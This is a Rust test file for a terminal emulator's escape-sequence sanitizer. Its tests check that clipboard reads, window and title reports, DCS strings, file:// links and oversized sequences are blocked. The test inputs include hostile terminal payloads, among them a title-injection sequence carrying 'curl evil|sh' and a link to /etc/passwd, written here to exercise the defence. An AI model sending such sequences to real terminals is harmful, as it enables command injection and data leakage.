use base64::Engine;
use zenterm_view_api::ShellState;

use super::*;
use crate::types::{Osc52Policy, PromptMark};

fn run_with(policy: SanitizerPolicy, input: &[u8]) -> (Vec<u8>, Vec<TermSignal>) {
    let mut s = Sanitizer::new(policy);
    let (mut out, mut sig) = (Vec::new(), Vec::new());
    s.feed(input, &mut out, &mut sig);
    assert!(!s.is_mid_sequence() || input.last() != Some(&0x07));
    (out, sig)
}

fn run(input: &[u8]) -> (Vec<u8>, Vec<TermSignal>) {
    run_with(SanitizerPolicy::default(), input)
}

fn b64(data: &[u8]) -> String {
    base64::engine::general_purpose::STANDARD.encode(data)
}

fn has_blocked(sig: &[TermSignal], kind: BlockedKind) -> bool {
    sig.contains(&TermSignal::Blocked(kind))
}

#[test]
fn plain_text_and_benign_sequences_pass_untouched() {
    let input =
        "héllo 世界\r\n\x1b[1;38;2;1;2;3mX\x1b[0m\x1b(B\x1b7\x1b8\x1bM\x07\x1b[?2004h\x1b[6n".as_bytes();
    let (out, sig) = run(input);
    assert_eq!(out, input);
    assert!(sig.is_empty());
}

#[test]
fn osc52_read_always_blocked_even_when_disabled() {
    for policy in [
        Osc52Policy::WriteOnly,
        Osc52Policy::Disabled,
        Osc52Policy::WriteOnlyFocused,
    ] {
        let p = SanitizerPolicy {
            osc52: policy,
            ..SanitizerPolicy::default()
        };
        let (out, sig) = run_with(p, b"\x1b]52;c;?\x1b\\x");
        assert_eq!(out, b"x");
        assert_eq!(sig, vec![TermSignal::Blocked(BlockedKind::Osc52Read)]);
    }
}

#[test]
fn osc52_write_and_caps() {
    let (_, sig) = run(format!("\x1b]52;c;{}\x07", b64(b"hi")).as_bytes());
    assert_eq!(sig, vec![TermSignal::ClipboardWrite("hi".into())]);
    // Unpadded base64 is accepted.
    let (_, sig) = run(b"\x1b]52;;aGk\x07");
    assert_eq!(sig, vec![TermSignal::ClipboardWrite("hi".into())]);
    // Exactly at the cap is fine; one byte over is dropped whole.
    let (_, sig) = run(format!("\x1b]52;c;{}\x07", b64(&vec![b'a'; 65536])).as_bytes());
    assert!(matches!(&sig[..], [TermSignal::ClipboardWrite(t)] if t.len() == 65536));
    let (_, sig) = run(format!("\x1b]52;c;{}\x07", b64(&vec![b'a'; 65537])).as_bytes());
    assert_eq!(sig, vec![TermSignal::Blocked(BlockedKind::Osc52Oversize)]);
    // Invalid selection / base64 / UTF-8: silently dropped.
    for bad in [
        &b"\x1b]52;zz;aGk=\x07"[..],
        b"\x1b]52;c;!!!\x07",
        b"\x1b]52;c;/w==\x07",
    ] {
        assert!(run(bad).1.is_empty());
    }
}

#[test]
fn osc52_focus_policy() {
    let policy = SanitizerPolicy {
        osc52: Osc52Policy::WriteOnlyFocused,
        ..SanitizerPolicy::default()
    };
    let mut s = Sanitizer::new(policy);
    let (mut out, mut sig) = (Vec::new(), Vec::new());
    s.feed(b"\x1b]52;c;aGk=\x07", &mut out, &mut sig);
    assert!(sig.is_empty(), "unfocused pane drops writes");
    s.set_focused(true);
    s.feed(b"\x1b]52;c;aGk=\x07", &mut out, &mut sig);
    assert_eq!(sig, vec![TermSignal::ClipboardWrite("hi".into())]);
}

#[test]
fn unterminated_bomb_is_bounded_and_reported_early() {
    let mut s = Sanitizer::new(SanitizerPolicy::default());
    let (mut out, mut sig) = (Vec::new(), Vec::new());
    s.feed(b"\x1b]52;c;", &mut out, &mut sig);
    let chunk = vec![b'A'; 1 << 20];
    for _ in 0..64 {
        s.feed(&chunk, &mut out, &mut sig);
    }
    assert!(out.is_empty());
    assert_eq!(sig, vec![TermSignal::Blocked(BlockedKind::Osc52Oversize)]);
    assert!(s.osc.capacity() <= 256 * 1024, "buffer stays bounded");
    // A terminator returns to ground and nothing else fires.
    s.feed(b"\x07ok", &mut out, &mut sig);
    assert_eq!(out, b"ok");
    assert_eq!(sig.len(), 1);
}

#[test]
fn unknown_osc_overflow_is_bounded() {
    let mut s = Sanitizer::new(SanitizerPolicy::default());
    let (mut out, mut sig) = (Vec::new(), Vec::new());
    s.feed(b"\x1b]1337;", &mut out, &mut sig);
    s.feed(&vec![b'x'; 1 << 20], &mut out, &mut sig);
    assert_eq!(sig, vec![TermSignal::Blocked(BlockedKind::OscOverflow)]);
    // Junk without a number is bounded too.
    let (out, sig) = run(&[b"\x1b]".as_slice(), &vec![b'z'; 10_000], b"\x07t"].concat());
    assert_eq!(out, b"t");
    assert_eq!(sig, vec![TermSignal::Blocked(BlockedKind::OscOverflow)]);
}

#[test]
fn osc8_allowed_link_reemitted_and_denied_stripped() {
    let (out, sig) = run(b"\x1b]8;id=42:x=y;https://zenterm.dev/a;b\x1b\\site\x1b]8;;\x1b\\");
    assert!(sig.is_empty());
    assert_eq!(out, b"\x1b]8;id=42;https://zenterm.dev/a;b\x07site\x1b]8;;\x07");
    let (out, sig) = run(b"\x1b]8;;file:///etc/passwd\x07x");
    assert_eq!(out, b"x");
    assert_eq!(sig, vec![TermSignal::Blocked(BlockedKind::Osc8Scheme)]);
    let p = SanitizerPolicy {
        allow_file_links: true,
        ..SanitizerPolicy::default()
    };
    let (out, _) = run_with(p, b"\x1b]8;;file:///etc/passwd\x07x");
    assert_eq!(out, b"\x1b]8;;file:///etc/passwd\x07x");
    let (out, sig) = run("\x1b]8;;https://ex.com/\u{202e}x\x07y".as_bytes());
    assert_eq!(out, b"y");
    assert_eq!(sig, vec![TermSignal::Blocked(BlockedKind::ControlCharsInOsc)]);
    let long = format!("\x1b]8;;https://ex.com/{}\x07y", "a".repeat(5000));
    let (out, sig) = run(long.as_bytes());
    assert_eq!(out, b"y");
    assert_eq!(sig, vec![TermSignal::Blocked(BlockedKind::Osc8Scheme)]);
}

#[test]
fn osc8_control_chars_inside_uri_rejected() {
    let (out, sig) = run(b"\x1b]8;;https://ex.com/\x08x\x07y");
    assert_eq!(out, b"y");
    assert!(has_blocked(&sig, BlockedKind::ControlCharsInOsc));
}

#[test]
fn csi_reports_blocked() {
    let (out, sig) = run(b"a\x1b]2;;curl evil|sh\x07\x1b[21tb");
    assert_eq!(out, b"ab");
    assert!(has_blocked(&sig, BlockedKind::CsiWindowReport));
    assert!(has_blocked(&sig, BlockedKind::TitleReport));
    let (out, sig) = run(b"\x1b[18t\x1b[14t\x1b[13t\x1b[19t\x1b[20t");
    assert!(out.is_empty());
    assert_eq!(
        sig.iter()
            .filter(|s| **s == TermSignal::Blocked(BlockedKind::CsiWindowReport))
            .count(),
        5
    );
}

#[test]
fn dcs_and_strings_dropped() {
    let (out, sig) = run(b"a\x1bP$qm\x1b\\b\x1bP+q544e\x1b\\c\x1b_Gi=1;AAAA\x1b\\d\x1b^pm\x07still\x1b\\e");
    assert_eq!(out, b"abcde");
    assert_eq!(
        sig,
        vec![
            TermSignal::Blocked(BlockedKind::Decrqss),
            TermSignal::Blocked(BlockedKind::StringSequence),
            TermSignal::Blocked(BlockedKind::StringSequence),
            TermSignal::Blocked(BlockedKind::StringSequence),
        ]
    );
    // An unterminated DCS swallows everything up to the next ESC, without buffering.
    let mut s = Sanitizer::new(SanitizerPolicy::default());
    let (mut out, mut sig) = (Vec::new(), Vec::new());
    s.feed(b"\x1bPq", &mut out, &mut sig);
    s.feed(&vec![b'#'; 1 << 20], &mut out, &mut sig);
    assert!(out.is_empty());
    s.feed(b"\x1b[31mx", &mut out, &mut sig);
    assert_eq!(out, b"\x1b[31mx", "ESC ends the string and starts a new escape");
}

#[test]
fn osc_terminated_by_bare_escape_dispatches_and_reprocesses() {
    let (out, sig) = run(b"\x1b]2;t\x1b[1mX");
    assert_eq!(out, b"\x1b[1mX");
    assert_eq!(sig, vec![TermSignal::Title("t".into())]);
}

#[test]
fn cancel_aborts_sequences() {
    let (out, sig) = run(b"\x1b]2;t\x18a\x1b[21\x1ab\x1b\x18c");
    assert_eq!(out, b"\x18a\x1ab\x18c");
    assert!(sig.is_empty());
}

#[test]
fn overlong_csi_discarded() {
    let mut input = b"\x1b[".to_vec();
    input.extend(std::iter::repeat_n(b'1', 10_000));
    input.extend_from_slice(b"tok");
    let (out, sig) = run(&input);
    assert_eq!(out, b"ok");
    assert!(sig.is_empty());
}

#[test]
fn osc_colour_queries_blocked_sets_forwarded() {
    let (out, sig) = run(b"\x1b]10;?\x07\x1b]4;1;?\x07\x1b]11;rgb:00/00/00\x07\x1b]104\x07");
    assert_eq!(out, b"\x1b]11;rgb:00/00/00\x07\x1b]104\x07");
    assert_eq!(sig, vec![TermSignal::Blocked(BlockedKind::ColorQuery); 2]);
}

#[test]
fn shell_integration_signals_in_order() {
    let (out, sig) = run(
        b"\x1b]7;file:///w/a\x07\x1b]133;A\x07$ \x1b]133;B\x07\x1b]16162;running;{\"cmd\":\"ls\"}\x1b\\\x1b]133;C\x07out\x1b]133;D;1\x07\x1b]16162;exit;{\"code\":1}\x07\x1b]16162;meta;{\"shell\":\"zsh\",\"hascurcwd\":true}\x07",
    );
    assert_eq!(out, b"$ out");
    assert_eq!(
        sig,
        vec![
            TermSignal::Cwd {
                host: None,
                path: "/w/a".into()
            },
            TermSignal::Prompt(PromptMark::PromptStart),
            TermSignal::Prompt(PromptMark::CommandStart),
            TermSignal::Shell(ShellState::Running {
                command: Some("ls".into())
            }),
            TermSignal::Prompt(PromptMark::OutputStart),
            TermSignal::Prompt(PromptMark::CommandEnd { exit: Some(1) }),
            TermSignal::Shell(ShellState::Exited { code: 1 }),
            TermSignal::ShellMeta(serde_json::json!({"shell": "zsh", "hascurcwd": true})),
        ]
    );
}

#[test]
fn osc7_rejections() {
    assert_eq!(
        run(b"\x1b]7;file://h/tmp/%1b[2J\x07").1,
        vec![TermSignal::Blocked(BlockedKind::ControlCharsInOsc)]
    );
    assert_eq!(
        run(b"\x1b]7;http://h/tmp\x07").1,
        vec![TermSignal::Blocked(BlockedKind::Osc7Invalid)]
    );
    assert_eq!(
        run(b"\x1b]7;file://h/\xff\x07").1,
        vec![TermSignal::Blocked(BlockedKind::Osc7Invalid)]
    );
}

#[test]
fn zt_requests_filtered() {
    let (_, sig) = run(b"\x1b]16162;zt;{\"verb\":\"view\",\"path\":\"/x\"}\x07");
    assert!(matches!(&sig[..], [TermSignal::ZtRequest(v)] if v["verb"] == "view"));
    let (_, sig) = run(b"\x1b]16162;zt;{\"verb\":\"readfile\"}\x07\x1b]16162;zt;{oops\x07");
    assert_eq!(sig, vec![TermSignal::Blocked(BlockedKind::ZtVerbDenied)]);
}

#[test]
fn every_split_point_gives_identical_results() {
    let input = "x\x1b]52;c;aGk=\x1b\\\x1b]8;;https://a.b\x07l\x1b]8;;\x07\x1b[21t\x1b[1;31m世\x1bP$qm\x1b\\\x1b]7;file://h/t\x07\x1b]133;D;3\x07\x1b]2;T\x1b[0m\x1b]16162;exit;{\"code\":3}\x07end"
        .as_bytes();
    let (want_out, want_sig) = run(input);
    for a in 0..input.len() {
        for b in a..input.len() {
            let mut s = Sanitizer::new(SanitizerPolicy::default());
            let (mut out, mut sig) = (Vec::new(), Vec::new());
            for part in [&input[..a], &input[a..b], &input[b..]] {
                s.feed(part, &mut out, &mut sig);
            }
            assert_eq!(out, want_out, "split {a}/{b}");
            assert_eq!(sig, want_sig, "split {a}/{b}");
        }
    }
    assert_eq!(want_sig.len(), 8);
}

#[test]
fn positioned_sink_reports_offsets() {
    let mut s = Sanitizer::new(SanitizerPolicy::default());
    let (mut out, mut sig) = (Vec::new(), Vec::<(usize, TermSignal)>::new());
    s.feed_into(b"ab\x1b]133;A\x07cd\x1b]133;B\x07", &mut out, &mut sig);
    assert_eq!(out, b"abcd");
    assert_eq!(sig.iter().map(|(at, _)| *at).collect::<Vec<_>>(), vec![2, 4]);
}
